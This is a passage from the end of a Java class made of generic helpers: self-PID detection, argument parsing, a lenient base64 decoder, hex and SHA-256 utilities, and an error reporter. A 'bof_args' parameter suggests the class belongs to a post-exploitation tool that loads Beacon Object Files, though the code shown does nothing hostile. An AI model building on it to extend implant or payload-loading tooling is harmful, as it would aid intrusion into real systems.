    private static String detectSelfPid() {
        try {
            Class ph = Class.forName("java.lang.ProcessHandle");
            Object cur = ph.getMethod("current", new Class[0]).invoke(null, new Object[0]);
            Object pid = ph.getMethod("pid", new Class[0]).invoke(cur, new Object[0]);
            if (pid != null) return String.valueOf(pid);
        } catch (Throwable ignored) {}
        try {
            String name = java.lang.management.ManagementFactory.getRuntimeMXBean().getName();
            int at = name != null ? name.indexOf('@') : -1;
            if (at > 0) return name.substring(0, at);
        } catch (Throwable ignored) {}
        return "";
    }

    private static byte[] resolveBofArgs(Map args) {
        if (args.get("bof_args") instanceof byte[]) return (byte[]) args.get("bof_args");
        if (args.get("args") instanceof byte[]) return (byte[]) args.get("args");
        String b64 = argString(args, "bof_args_b64", argString(args, "args_b64", "")).trim();
        if (b64.length() > 0) {
            byte[] dec = decodeBase64Lenient(b64);
            if (dec != null) return dec;
        }
        return new byte[0];
    }

    private static int base64Val(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+') return 62;
        if (c == '/') return 63;
        return -1;
    }

    private static byte[] decodeBase64Lenient(String raw) {
        if (raw == null || raw.length() == 0) return null;
        int sig = 0, pad = 0;
        boolean padSeen = false;
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
            if (c == '=') { padSeen = true; pad++; continue; }
            if (padSeen || base64Val(c) < 0) return null;
            sig++;
        }
        if (sig == 0 || ((sig + pad) % 4) != 0 || (sig % 4) == 1) return null;
        int outLen = (sig / 4) * 3 + (sig % 4 == 2 ? 1 : (sig % 4 == 3 ? 2 : 0));
        byte[] decoded = new byte[outLen];
        int[] quad = new int[4];
        int q = 0, op = 0;
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
            if (c == '=') break;
            quad[q++] = base64Val(c);
            if (q == 4) {
                decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
                decoded[op++] = (byte) ((quad[1] << 4) | (quad[2] >> 2));
                decoded[op++] = (byte) ((quad[2] << 6) | quad[3]);
                q = 0;
            }
        }
        if (q == 2) decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
        else if (q == 3) {
            decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
            decoded[op++] = (byte) ((quad[1] << 4) | (quad[2] >> 2));
        }
        return decoded;
    }

    private static void writeBE16(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 8) & 0xFF);
        b[off + 1] = (byte) (v & 0xFF);
    }

    private static void writeBE32(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 24) & 0xFF);
        b[off + 1] = (byte) ((v >>> 16) & 0xFF);
        b[off + 2] = (byte) ((v >>> 8) & 0xFF);
        b[off + 3] = (byte) (v & 0xFF);
    }

    private static String sha256Hex(byte[] data) {
        try { return hexEncode(MessageDigest.getInstance("SHA-256").digest(data)); }
        catch (Exception e) { throw new RuntimeException(e); }
    }

    private static String randomHex(int n) {
        byte[] b = new byte[n];
        new SecureRandom().nextBytes(b);
        return hexEncode(b);
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String bytesToUtf8(byte[] b) {
        try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
    }

    private static int parseTimeoutMs(String raw) {
        int v = parseInt(raw, DEFAULT_TIMEOUT_MS);
        if (v < 100) v = DEFAULT_TIMEOUT_MS;
        if (v > MAX_TIMEOUT_MS) v = MAX_TIMEOUT_MS;
        return v;
    }

    private static boolean isTrue(String s) {
        return "1".equals(s) || "true".equalsIgnoreCase(s);
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static String argString(Map args, String key, String def) {
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) return bytesToUtf8((byte[]) v);
        return String.valueOf(v);
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
